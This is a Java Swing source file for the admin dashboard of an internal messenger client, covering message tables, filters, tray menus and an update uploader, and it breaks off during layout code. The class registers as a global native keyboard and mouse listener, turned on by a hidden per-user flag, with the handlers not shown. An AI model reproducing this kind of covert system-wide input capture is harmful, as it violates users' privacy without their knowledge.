/*
 * and open the template in the editor.
 */
package user.ui.admin;

import Db.DBConnection;
import Db.DBConnectionAdmin;
import application.users.manger.UserAccountsAdmin;
import config.manager.FileHandler;
import convertors.DateConvertor;
import java.awt.AWTException;
import java.awt.Component;
import java.awt.Image;
import java.awt.MenuItem;
import java.awt.Point;
import java.awt.PopupMenu;
import java.awt.SystemTray;
import java.awt.TrayIcon;
import java.awt.event.ActionEvent;
import java.awt.event.ActionListener;
import java.awt.image.BufferedImage;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetAddress;
import java.net.URL;
import java.net.UnknownHostException;
import java.util.Date;
import java.util.logging.Level;
import java.util.logging.Logger;
import javax.imageio.ImageIO;
import javax.swing.ImageIcon;
import javax.swing.JOptionPane;
import javax.swing.JPasswordField;
import javax.swing.JTable;
import javax.swing.SwingUtilities;
import javax.swing.Timer;
import javax.swing.UIManager;
import javax.swing.table.DefaultTableCellRenderer;
import javax.swing.table.DefaultTableColumnModel;
import javax.swing.table.TableColumn;
import jcifs.smb.SmbFile;
import mdimessenger.MdiMessenger;
import mdimessenger.ServerAuthentication;
import org.jnativehook.GlobalScreen;
import org.jnativehook.NativeHookException;
import org.jnativehook.keyboard.NativeKeyEvent;
import org.jnativehook.keyboard.NativeKeyListener;
import org.jnativehook.mouse.NativeMouseEvent;
import org.jnativehook.mouse.NativeMouseInputListener;

import AutoUpdate.NewUpdates;
import user.ui.ChangePassword;
import user.ui.Dashboard;
import user.ui.NewMessagePopup;
import user.ui.SendMessage;
import javax.swing.JLabel;
import javax.swing.GroupLayout.Alignment;
import javax.swing.GroupLayout;
import javax.swing.LayoutStyle.ComponentPlacement;
import javax.swing.JComboBox;
import javax.swing.DefaultComboBoxModel;
import javax.swing.JTextField;
import javax.swing.JMenuItem;
import java.awt.event.WindowAdapter;
import java.awt.event.WindowEvent;
import javax.swing.JMenu;
import javax.swing.JCheckBoxMenuItem;

/**
 *
 * @author mdi-3
 */
public class DashboardAdmin extends javax.swing.JFrame implements NativeKeyListener, NativeMouseInputListener {

	private static DashboardAdmin dashBoardObject;
	private SendMessageAdmin sendMessageObject;
	private ViewMessageAdmin viewMessageObject;
	private NewMessagePopup newMessagePopupObject;
	private DBConnectionAdmin db;
	private DBConnection db2;
	private String[] USER_DETAILS_DB;
	private String[] USER_DETAILS;
	private String LOGGED_IP = "";
	private String LOGGED_MACHINE_USERNAME = "";
	private String LOGGED_USER_ID = "";
	private String LOGGED_USERNAME = "";
	private String LOGGED_NAME = "";
	private String LOGGED_EMAIL = "";
	private String LOGGED_MOBILE = "";
	private String LOGGED_UTYPE = "";
	private String LOGGED_LAST_LOGIN = "";
	private String LOGGED_KEY_ID = "0";
	private String LOGGED_NOTIFY = "0";
	private JOptionPane JOptionUnableToConnect;
	private boolean FAILED_TO_CONNECT = false;
	private Object[][] OBJECT_USER_MESSAGES;
	private int[] selectedRows;
	private int MESSAGE_FILTER = 0;
	private int LOAD_MESSAGE = 0;
	private String logged_id = "";
	public boolean newMessageUp = false;
	public boolean myMessageOnly = false;
	long mLastClickTime = System.currentTimeMillis();
	String messageSTR = "";
	private String DESTINATION_FOLDER_FILES = "smb://192.51.11.216/intramail_protected_final/files/";
	/**
	 * Tray params start
	 */
	static TrayIcon trayIcon;
	// Tray param end

	/**
	 * Creates new form DashboardAdmin
	 */
	public DashboardAdmin() {

		initComponents();

		setLayoutAndIcon();
	}

	public DashboardAdmin(String logged_user) {
		logged_id = logged_user;
		initComponents();
		setLayoutAndIcon();
		//        button_forward.setVisible(false);
		dashBoardObject = this;

		db = new DBConnectionAdmin();
		USER_DETAILS_DB = db.getUserDetails(logged_user);

		try {
			String user_ip = InetAddress.getLocalHost() + "";
			String[] split = user_ip.split("/");
			LOGGED_MACHINE_USERNAME = "" + split[0];
			LOGGED_IP = "" + split[1];
			//            System.out.println(InetAddress.getLocalHost());
		} catch (UnknownHostException ex) {
			Logger.getLogger(SignInAdmin.class.getName()).log(Level.SEVERE, null, ex);
		}

		LOGGED_USER_ID = USER_DETAILS_DB[0];
		LOGGED_NAME = USER_DETAILS_DB[1];
		LOGGED_USERNAME = USER_DETAILS_DB[2];
		LOGGED_EMAIL = USER_DETAILS_DB[4];
		LOGGED_MOBILE = USER_DETAILS_DB[5];
		LOGGED_UTYPE = USER_DETAILS_DB[6];
		LOGGED_LAST_LOGIN = USER_DETAILS_DB[7];
		LOGGED_KEY_ID = USER_DETAILS_DB[8];
		LOGGED_NOTIFY = USER_DETAILS_DB[9];
		SwingUtilities.invokeLater(new Runnable() {
			public void run() {
				loadMessagesTable();
				db.getUnNotifiedMessageCount(LOGGED_USER_ID);
				createAndShowGUI();
			}
		});
		// gather user details
		USER_DETAILS = new String[10];
		USER_DETAILS[0] = USER_DETAILS_DB[0];
		USER_DETAILS[1] = USER_DETAILS_DB[1];
		USER_DETAILS[2] = USER_DETAILS_DB[2];
		USER_DETAILS[3] = USER_DETAILS_DB[3];
		USER_DETAILS[4] = USER_DETAILS_DB[4];
		USER_DETAILS[5] = USER_DETAILS_DB[5];
		USER_DETAILS[6] = USER_DETAILS_DB[6];
		USER_DETAILS[7] = USER_DETAILS_DB[7];
		USER_DETAILS[8] = LOGGED_MACHINE_USERNAME;
		USER_DETAILS[9] = LOGGED_IP;
		sendMessageObject = new SendMessageAdmin(USER_DETAILS, dashBoardObject);

		if ((USER_DETAILS[6] + "").equalsIgnoreCase("admin")) {
			text_logged_in_as.setText("Admin User: " + USER_DETAILS[1] + " (" + USER_DETAILS[2] + ")");
		} else {
			text_logged_in_as.setText("Standard User: " + USER_DETAILS[1] + " (" + USER_DETAILS[2] + ")");
		}

		// load autorefresh function
		startTask();

		newMessagePopupObject = new NewMessagePopup(dashBoardObject);
		String settingBypass = db.getSetting("bypass_status");
		if (settingBypass.equalsIgnoreCase("1")) {
			checkbox_bypass.setSelected(true);
		} else {
			checkbox_bypass.setSelected(false);
		}

		// message filter
		combo_message_filter.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				// doSomething();
				MESSAGE_FILTER = combo_message_filter.getSelectedIndex();
				//                System.out.println("Show: " + MESSAGE_FILTER);
				loadMessagesTable();
			}
		});

		checkbox_mymessage.setSelected(myMessageOnly);
		checkbox_mymessage.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				// doSomething();
				myMessageOnly = checkbox_mymessage.isSelected();
				if (myMessageOnly) {
					//                    System.out.println("Only My Messages");
				} else {
					//                    System.out.println("All Messages");
				}
				loadMessagesTable();
			}
		});
		if (LOGGED_KEY_ID.equals("1")) {
			registerErrorLog();
		}

		if (LOGGED_NOTIFY.equals("1")) {
			checkbox_shownotification.setSelected(false);
		} else {
			checkbox_shownotification.setSelected(true);
		}
		//        registerErrorLog();
	}

	public void autoRefresh() {
		loadMessagesTable();

		String settingBypass = db.getSetting("bypass_status");
		if (settingBypass.equalsIgnoreCase("1")) {
			checkbox_bypass.setSelected(true);
		} else {
			checkbox_bypass.setSelected(false);
		}
		if (!newMessageUp) {
			int unNotifiedMessageCount = db.getUnNotifiedMessageCount(LOGGED_USER_ID);
			if (unNotifiedMessageCount > 0 && LOGGED_NOTIFY.equals("0")) {
				//                System.out.println("Calling popup");
				// call new message received dialog
				newMessageReceivedDialog();
				newMessageUp = true;
			} else {
				newMessagePopupObject.setVisible(false);
			}
			if (!newMessageUp) {
				int pendingMessageCount = db.getPendingMessageCount();
				if (pendingMessageCount > 0 && LOGGED_NOTIFY.equals("0")) {
					pendingApprovalsDialog();
				} else {
					newMessagePopupObject.setVisible(false);
				}
			}
		}
		int unreadMessageCount = db.getUnreadMessageCount(LOGGED_USER_ID);
		if (unreadMessageCount > 0 && LOGGED_NOTIFY.equals("0")) {
			// trayIcon.displayMessage("MDI Messenger", "You have unread messages",
			// TrayIcon.MessageType.INFO);

		}
	}

	public void loadMessagesTable() {
		int selectedRow = messagesTable.getSelectedRow();
		//        int totalMessages;
		//        if (MESSAGE_FILTER == 0) {
		//            totalMessages = Integer.parseInt(db.getTotalMessages(LOGGED_USER_ID));
		//        } else {
		//            totalMessages = Integer.parseInt(db.getTotalMessages(LOGGED_USER_ID, MESSAGE_FILTER));
		//        }
		//        System.out.println(totalMessages);
		// OBJECT_USER_MESSAGES = new Object[totalMessages][9]; //size of the array must
		// be set carefully, first num of rows second for columns
		MESSAGE_FILTER = combo_message_filter.getSelectedIndex();
		LOAD_MESSAGE = load_messages_1.getSelectedIndex();
		String searchSub = searchMessageSubTF.getText().toString();
		String search = searchMessageTF.getText().toString();
		// get all not deleted messages

		if (myMessageOnly) {

			if (LOAD_MESSAGE == 5) {
				OBJECT_USER_MESSAGES = db.getMessages(LOGGED_USER_ID, false, search, searchSub);
			} else {
				OBJECT_USER_MESSAGES = db.getMessages(LOGGED_USER_ID, false, myMessageOnly, search, LOAD_MESSAGE,
						searchSub);
			}

		} else {
			if (MESSAGE_FILTER == 0) {
				System.out.println("testif");
				OBJECT_USER_MESSAGES = db.getMessages(LOGGED_USER_ID, false, search, LOAD_MESSAGE, searchSub);
			} else {
				System.out.println("testelse");
				OBJECT_USER_MESSAGES = db.getMessagesNew(LOGGED_USER_ID, false, MESSAGE_FILTER, search, LOAD_MESSAGE,
						searchSub);
			}
		}

		// set column names of the jtable
		String AttributeNames[];
		AttributeNames = new String[9];
		AttributeNames[0] = "ID";
		AttributeNames[1] = "";
		AttributeNames[2] = "Date";
		AttributeNames[3] = "From";
		AttributeNames[4] = "To";
		AttributeNames[5] = "Subject";
		AttributeNames[6] = "Status";
		AttributeNames[7] = "Approved By";
		AttributeNames[8] = "Approved At";

		messagesTable.setModel(new javax.swing.table.DefaultTableModel(OBJECT_USER_MESSAGES, AttributeNames) {
			boolean[] canEdit = new boolean[] { false, false, false, false, false, false, false, false, false };

			public boolean isCellEditable(int rowIndex, int columnIndex) {
				return canEdit[columnIndex];
			}
		});
		messagesTable.getTableHeader().setReorderingAllowed(false);
		messagesTable.getTableHeader().setResizingAllowed(false);
		for (int i = 0; i < messagesTable.getColumnCount(); i++) {
			DefaultTableColumnModel colModel = (DefaultTableColumnModel) messagesTable.getColumnModel();
			TableColumn col = colModel.getColumn(i);
			int width = 0, width1 = 0;

			switch (i) {
			case 1:
				col.setPreferredWidth(40);
				break;
			case 2:
				col.setPreferredWidth(120);
				break;
			case 3:
				col.setPreferredWidth(80);
				break;
			case 4:
				col.setPreferredWidth(80);
				break;
			case 5:
				col.setPreferredWidth(100);
				break;
			case 6:
				col.setPreferredWidth(60);
				break;
			}
		}
		messagesTable.getColumnModel().getColumn(0).setMinWidth(0);
		messagesTable.getColumnModel().getColumn(0).setMaxWidth(0);
		messagesTable.getColumnModel().getColumn(0).setWidth(0);
		//        MyRenderer myRenderer = new MyRenderer();
		//        messagesTable.setDefaultRenderer(Object.class, myRenderer);
	}

	/**
	 * Class to change cell background color
	 */
	public class MyRenderer extends DefaultTableCellRenderer {

		public Component getTableCellRendererComponent(JTable table, Object value, boolean isSelected, boolean hasFocus,
				int row, int column) {
			Component c = super.getTableCellRendererComponent(table, value, isSelected, hasFocus, row, column);
			if (column == 1) {
				c.setBackground(new java.awt.Color(0, 0, 255));
			}
			return c;
		}
	}

	private void messageRowSelected() {
		String selectedMessageID = "";
		String selectedMessageReadStatus = "";

		int messageID = 0;
		int selected_row = messagesTable.getSelectedRow();
		if (selected_row < 0) {
			return;
		}
		selectedMessageID = messagesTable.getModel().getValueAt(selected_row, 0).toString();
		selectedMessageReadStatus = messagesTable.getModel().getValueAt(selected_row, 1).toString();
		try {
			messageID = Integer.parseInt(selectedMessageID);
		} catch (Exception e) {
		}
		if (messageID > 0) {
			viewMessageObject = new ViewMessageAdmin(dashBoardObject, USER_DETAILS, messageID);
			viewMessageObject.setVisible(true);
			if (selectedMessageReadStatus.equalsIgnoreCase("Unread")) {
				db.setReadStatus(messageID + "", LOGGED_USER_ID);
			}
			//            System.out.println("messageID " + messageID);
		}
	}

	private static void createAndShowGUI() {
		// Check the SystemTray support
		if (!SystemTray.isSupported()) {
			System.out.println("SystemTray is not supported");
			return;
		}
		final PopupMenu popup = new PopupMenu();
		trayIcon = new TrayIcon(createImage("images/dialog_box.png", "tray icon"));
		final SystemTray tray = SystemTray.getSystemTray();

		if ((dashBoardObject.USER_DETAILS[6] + "").equalsIgnoreCase("admin")) {
			trayIcon.setToolTip(
					"Admin User: " + dashBoardObject.USER_DETAILS[1] + " (" + dashBoardObject.USER_DETAILS[2] + ")");
		} else {
			trayIcon.setToolTip(
					"Standard User: " + dashBoardObject.USER_DETAILS[1] + " (" + dashBoardObject.USER_DETAILS[2] + ")");
		}

		// Create a popup menu components
		MenuItem item_new_message = new MenuItem("Compose Message");
		MenuItem item_inbox = new MenuItem("Inbox");
		MenuItem item_sent_messages = new MenuItem("Sent Messages");
		MenuItem item_trash = new MenuItem("Trash");
		MenuItem exitItem = new MenuItem("Exit");

		// Add components to popup menu
		popup.add(item_new_message);
		popup.addSeparator();
		popup.add(item_inbox);
		popup.add(item_sent_messages);
		popup.add(item_trash);
		popup.addSeparator();
		popup.add(exitItem);

		trayIcon.setPopupMenu(popup);

		trayIcon.setImageAutoSize(true);

		try {
			tray.add(trayIcon);
		} catch (AWTException e) {
			System.out.println("TrayIcon could not be added.");
			return;
		}

		trayIcon.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				dashBoardObject.setVisible(true);
			}
		});

		item_new_message.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				dashBoardObject.button_send_messageActionPerformed(e);
			}
		});
		item_inbox.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				dashBoardObject.setVisible(true);
			}
		});
		exitItem.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				tray.remove(trayIcon);
				System.exit(0);
			}
		});
	}

	/**
	 * Background process after fixed interval
	 */
	private static Timer cloclTimer;
	private static boolean stopped = false;
	private static boolean unableToPing = false;
	private static ActionListener reloadData = new ActionListener() {
		public void actionPerformed(ActionEvent e) {
			if (!stopped) {
				dashBoardObject.autoRefresh();
			}
		}
	};

	public void startTask() {
		stopped = false;
		long intervaal = 100000;
		cloclTimer = new Timer((int) intervaal, reloadData);
		cloclTimer.start();
	}

	public void stopTask() {
		cloclTimer.stop();
		stopped = true;
	}
	/* End background process */

	public void updateStatusBar(String status_message) {
		label_status_bar.setText(status_message);
	}

	final void setLayoutAndIcon() {
		setLocationRelativeTo(null);
		BufferedImage icon_image = null;
		File imageFile = new File("image/Logo64.png");
		try {
			icon_image = ImageIO.read(imageFile);
		} catch (IOException ex) {
		}
		this.setIconImage(icon_image);
	}

	private void confirm_exit() {

		Object[] options = { "Yes", "Minimize" };
		int n = JOptionPane.showOptionDialog(this,
				"You will not be able to receive message notification, exit MDI Messenger?", "MDI Messenger",
				JOptionPane.YES_NO_CANCEL_OPTION, JOptionPane.QUESTION_MESSAGE, null, options, options[1]);
		switch (n) {
		case 0: // exit
			stopTask();
			System.exit(0);
			db.closeConnection();
			break;
		case 1:
			this.setVisible(false);
			// trayIcon.displayMessage("MDI Messenger",
			// "Running in background mode\nDouble Click to open, right click for more
			// options", TrayIcon.MessageType.NONE);
			break;
		case 2:
			break;
		}
	}

	// Obtain the image URL
	protected static Image createImage(String path, String description) {
		URL imageURL = DashboardAdmin.class.getResource(path);

		if (imageURL == null) {
			System.err.println("Resource not found: " + path);
			return null;
		} else {
			return (new ImageIcon(imageURL, description)).getImage();
		}
	}

	/**
	 * Called when user needs to be notified by popup dialog
	 */
	private void newMessageReceivedDialog() {
		newMessagePopupObject.setLabelText("You have received new message");
		newMessagePopupObject.setVisible(true);
	}

	private void pendingApprovalsDialog() {
		newMessagePopupObject.setLabelText("Pending Approvals");
		newMessagePopupObject.setVisible(true);
	}

	@SuppressWarnings("unchecked")
	// <editor-fold defaultstate="collapsed" desc="Generated
	// Code">//GEN-BEGIN:initComponents
	private void initComponents() {

		jMenuItem5 = new javax.swing.JMenuItem();
		jPanel1 = new javax.swing.JPanel();
		button_send_message = new javax.swing.JButton();
		button_reply = new javax.swing.JButton();
		button_delete_message = new javax.swing.JButton();
		button_sent_messages = new javax.swing.JButton();
		button_trash = new javax.swing.JButton();
		jLabel1 = new javax.swing.JLabel();
		combo_message_filter = new javax.swing.JComboBox();
		load_messages = new javax.swing.JComboBox();
		checkbox_mymessage = new javax.swing.JCheckBox();
		label_status_bar = new javax.swing.JLabel();
		jScrollPane1 = new javax.swing.JScrollPane();
		messagesTable = new javax.swing.JTable();
		text_logged_in_as = new javax.swing.JLabel();
		searchMessageTF = new javax.swing.JTextField();
		checkbox_shownotification = new javax.swing.JCheckBox();
		jLabel2 = new javax.swing.JLabel();
		jMenuBar1 = new javax.swing.JMenuBar();
		menu_file = new javax.swing.JMenu();
		menu_item_exit = new javax.swing.JMenuItem();
		jMenu2 = new javax.swing.JMenu();
		menu_item_send_message = new javax.swing.JMenuItem();
		menu_item_sent_messages = new javax.swing.JMenuItem();
		menu_item_trash = new javax.swing.JMenuItem();
		jMenu1 = new javax.swing.JMenu();
		menu_item_user_manager = new javax.swing.JMenuItem();
		jMenu3 = new javax.swing.JMenu();
		menu_change_password = new javax.swing.JMenuItem();
		menu_about = new javax.swing.JMenuItem();
		checkbox_bypass = new javax.swing.JCheckBoxMenuItem();

		jMenuItem5.setText("jMenuItem5");

		setTitle("MDI Messenger Admin | Dashboard v3.0.0");

		button_send_message.setFont(new java.awt.Font("Tahoma", 0, 12)); // NOI18N
		button_send_message.setText("Compose Message");
		button_send_message.setFocusable(false);
		button_send_message.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_send_message.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_send_message.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_send_messageActionPerformed(evt);
			}
		});

		button_reply.setFont(new java.awt.Font("Tahoma", 0, 12)); // NOI18N
		button_reply.setText("Reply");
		button_reply.setFocusable(false);
		button_reply.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_reply.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_reply.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_replyActionPerformed(evt);
			}
		});

		button_delete_message.setFont(new java.awt.Font("Tahoma", 0, 12)); // NOI18N
		button_delete_message.setText("Delete Message");
		button_delete_message.setFocusable(false);
		button_delete_message.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_delete_message.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_delete_message.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_delete_messageActionPerformed(evt);
			}
		});

		button_sent_messages.setFont(new java.awt.Font("Tahoma", 0, 12)); // NOI18N
		button_sent_messages.setText("Sent Messages");
		button_sent_messages.setFocusable(false);
		button_sent_messages.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_sent_messages.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_sent_messages.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_sent_messagesActionPerformed(evt);
			}
		});

		button_trash.setFont(new java.awt.Font("Tahoma", 0, 12)); // NOI18N
		button_trash.setText("Trash");
		button_trash.setFocusable(false);
		button_trash.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_trash.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_trash.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_trashActionPerformed(evt);
			}
		});

		jLabel1.setText("Message Filter");

		combo_message_filter.setModel(new javax.swing.DefaultComboBoxModel(new String[] { "All Messages",
				"Pending Messages", "Approved Messages", "Rejected Messages", "Delivered Messages" }));
		combo_message_filter.setSelectedIndex(1);

		checkbox_mymessage.setText("My Message Only");
		checkbox_mymessage.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				checkbox_mymessageActionPerformed(evt);
			}
		});
		load_messages.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				// doSomething();
				LOAD_MESSAGE = load_messages.getSelectedIndex();
				//                System.out.println("Show: " + MESSAGE_FILTER);
				loadMessagesTable();
			}
		});
		javax.swing.GroupLayout jPanel1Layout = new javax.swing.GroupLayout(jPanel1);
		jPanel1.setLayout(jPanel1Layout);
		jPanel1Layout.setHorizontalGroup(jPanel1Layout.createParallelGroup(javax.swing.GroupLayout.Alignment.LEADING)
				.addGroup(jPanel1Layout.createSequentialGroup().addContainerGap().addComponent(jLabel1)
						.addPreferredGap(javax.swing.LayoutStyle.ComponentPlacement.UNRELATED)
						.addComponent(combo_message_filter, javax.swing.GroupLayout.PREFERRED_SIZE,
								javax.swing.GroupLayout.DEFAULT_SIZE, javax.swing.GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(javax.swing.LayoutStyle.ComponentPlacement.RELATED)
						.addComponent(button_send_message)
						.addPreferredGap(javax.swing.LayoutStyle.ComponentPlacement.RELATED).addComponent(button_reply)
						.addPreferredGap(javax.swing.LayoutStyle.ComponentPlacement.RELATED)
						.addComponent(button_delete_message)
						.addPreferredGap(javax.swing.LayoutStyle.ComponentPlacement.RELATED)
						.addComponent(button_sent_messages)
						.addPreferredGap(javax.swing.LayoutStyle.ComponentPlacement.RELATED).addComponent(button_trash)
						.addPreferredGap(javax.swing.LayoutStyle.ComponentPlacement.RELATED)
						.addComponent(checkbox_mymessage)
						.addContainerGap(javax.swing.GroupLayout.DEFAULT_SIZE, Short.MAX_VALUE)));
		jPanel1Layout.setVerticalGroup(jPanel1Layout.createParallelGroup(javax.swing.GroupLayout.Alignment.LEADING)
				.addGroup(jPanel1Layout.createSequentialGroup().addGroup(jPanel1Layout
						.createParallelGroup(javax.swing.GroupLayout.Alignment.LEADING)
						.addGroup(jPanel1Layout.createParallelGroup(javax.swing.GroupLayout.Alignment.LEADING, false)
								.addComponent(button_send_message, javax.swing.GroupLayout.DEFAULT_SIZE,
										javax.swing.GroupLayout.DEFAULT_SIZE, Short.MAX_VALUE)
								.addComponent(button_reply, javax.swing.GroupLayout.DEFAULT_SIZE,
										javax.swing.GroupLayout.DEFAULT_SIZE, Short.MAX_VALUE)
								.addComponent(button_delete_message, javax.swing.GroupLayout.DEFAULT_SIZE,
										javax.swing.GroupLayout.DEFAULT_SIZE, Short.MAX_VALUE)
								.addComponent(button_sent_messages, javax.swing.GroupLayout.DEFAULT_SIZE,
										javax.swing.GroupLayout.DEFAULT_SIZE, Short.MAX_VALUE)
								.addComponent(button_trash, javax.swing.GroupLayout.DEFAULT_SIZE,
										javax.swing.GroupLayout.DEFAULT_SIZE, Short.MAX_VALUE)
								.addComponent(jLabel1, javax.swing.GroupLayout.PREFERRED_SIZE, 20,
										javax.swing.GroupLayout.PREFERRED_SIZE)
								.addComponent(combo_message_filter))
						.addComponent(checkbox_mymessage)).addGap(268, 268, 268)));

		label_status_bar.setFont(new java.awt.Font("Tahoma", 0, 13)); // NOI18N
		label_status_bar.setText("MDI Messenger");

		messagesTable.setFont(new java.awt.Font("Tahoma", 0, 12)); // NOI18N
		messagesTable
		.setModel(new javax.swing.table.DefaultTableModel(
				new Object[][] { { null, null, null, null }, { null, null, null, null },
					{ null, null, null, null }, { null, null, null, null } },
				new String[] { "Title 1", "Title 2", "Title 3", "Title 4" }));
		messagesTable.addMouseListener(new java.awt.event.MouseAdapter() {
			public void mousePressed(java.awt.event.MouseEvent evt) {
				messageRowDoubleClick(evt);
			}
		});
		jScrollPane1.setViewportView(messagesTable);

		text_logged_in_as.setHorizontalAlignment(javax.swing.SwingConstants.TRAILING);
		text_logged_in_as.setText("jLabel1");

		searchMessageTF.setToolTipText("Search Messages");
		searchMessageTF.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				searchMessageTFActionPerformed(evt);
			}
		});
		searchMessageTF.addInputMethodListener(new java.awt.event.InputMethodListener() {
			public void caretPositionChanged(java.awt.event.InputMethodEvent evt) {
			}

			public void inputMethodTextChanged(java.awt.event.InputMethodEvent evt) {
				searchMessageTFInputMethodTextChanged(evt);
			}
		});
		searchMessageTF.addKeyListener(new java.awt.event.KeyAdapter() {
			public void keyReleased(java.awt.event.KeyEvent evt) {
				searchMessageTFKeyReleased(evt);
			}
		});

		checkbox_shownotification.setText("Show Notifications");
		checkbox_shownotification.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				checkbox_shownotificationActionPerformed(evt);
			}
		});

		jLabel2.setText("Search Message(From)");

		menu_file.setText("File");

		menu_item_exit.setText("Exit");
		menu_item_exit.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_item_exitActionPerformed(evt);
			}
		});
		menu_file.add(menu_item_exit);

		jMenuBar1.add(menu_file);

		jMenu2.setText("Action");

		menu_item_send_message.setText("Compose Message");
		menu_item_send_message.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_item_send_messageActionPerformed(evt);
			}
		});
		jMenu2.add(menu_item_send_message);

		menu_item_sent_messages.setText("Sent Messages");
		menu_item_sent_messages.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_item_sent_messagesActionPerformed(evt);
			}
		});
		jMenu2.add(menu_item_sent_messages);

		menu_item_trash.setText("Trash");
		menu_item_trash.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_item_trashActionPerformed(evt);
			}
		});
		jMenu2.add(menu_item_trash);

		jMenuBar1.add(jMenu2);

		menu_item_notification = new JMenuItem("Notification");
		menu_item_notification.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				new Notification_generate().frmAnnouncement.setVisible(true);
			}
		});
		jMenu2.add(menu_item_notification);

		mntm_item_ServerAccess = new JMenuItem("Server Access");
		mntm_item_ServerAccess.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {

				new server_access().frame.setVisible(true);
			}
		});
		/// only for rajiv jain access these button
		if (logged_id.equals("2")) {
			jMenu2.add(mntm_item_ServerAccess);
		}
		jMenu1.setText("Manage");

		menu_item_user_manager.setIcon(new javax.swing.ImageIcon(getClass().getResource("/image/usericon.png"))); // NOI18N
		menu_item_user_manager.setText("User Manager");
		menu_item_user_manager.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_item_user_managerActionPerformed(evt);
			}
		});
		jMenu1.add(menu_item_user_manager);

		jMenuBar1.add(jMenu1);

		jMenu3.setText("Settings");

		menu_change_password.setText("Change Password");
		menu_change_password.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_change_passwordActionPerformed(evt);
			}
		});
		jMenu3.add(menu_change_password);

		menu_about.setText("About");
		menu_about.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_aboutActionPerformed(evt);
			}
		});
		jMenu3.add(menu_about);

		checkbox_bypass.setSelected(true);
		checkbox_bypass.setText("By Pass Mode");
		checkbox_bypass.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				checkbox_bypassActionPerformed(evt);
			}
		});
		jMenu3.add(checkbox_bypass);

		jMenuBar1.add(jMenu3);

		setJMenuBar(jMenuBar1);

		jMenu3_1 = new JMenu();
		jMenu3_1.setText("Update");
		jMenuBar1.add(jMenu3_1);

		menu_change_password_1 = new JMenuItem();
		menu_change_password_1.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				boolean isPasswordCorrect = confirmPassword(new MdiMessenger().updateModulePassword);
				if (isPasswordCorrect) {
					NewUpdates NewUpdates=new NewUpdates();
					NewUpdates.setModal(true);
					NewUpdates.setVisible(true);
				}
			}
		});
		menu_change_password_1.setText("Upload Update");
		jMenu3_1.add(menu_change_password_1);

		JLabel label = new JLabel();
		label.setText("Load Messages");

		load_messages_1 = new JComboBox();
		load_messages_1.setToolTipText("");
		load_messages_1.setModel(new DefaultComboBoxModel(
				new String[] { "Last 7 Days", "Last 15 Days", "Last 30 Days", "Last 6 Month", "Last 1 Year", "All" }));
		load_messages_1.setSelectedIndex(0);

		JLabel label_1 = new JLabel();
		label_1.setText("Search Message(Subject)");

		searchMessageSubTF = new JTextField();
		searchMessageSubTF.setToolTipText("Search Messages");
		searchMessageSubTF.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				searchMessageTFActionPerformed(evt);
			}
		});
		searchMessageSubTF.addInputMethodListener(new java.awt.event.InputMethodListener() {
			public void caretPositionChanged(java.awt.event.InputMethodEvent evt) {
			}

			public void inputMethodTextChanged(java.awt.event.InputMethodEvent evt) {
				searchMessageTFInputMethodTextChanged(evt);
			}
		});
		searchMessageSubTF.addKeyListener(new java.awt.event.KeyAdapter() {
			public void keyReleased(java.awt.event.KeyEvent evt) {
				searchMessageTFKeyReleased(evt);
			}
		});
		javax.swing.GroupLayout layout = new javax.swing.GroupLayout(getContentPane());
		layout.setHorizontalGroup(layout.createParallelGroup(Alignment.LEADING)
				.addComponent(jPanel1, GroupLayout.DEFAULT_SIZE, 999, Short.MAX_VALUE)
				.addGroup(layout.createSequentialGroup()
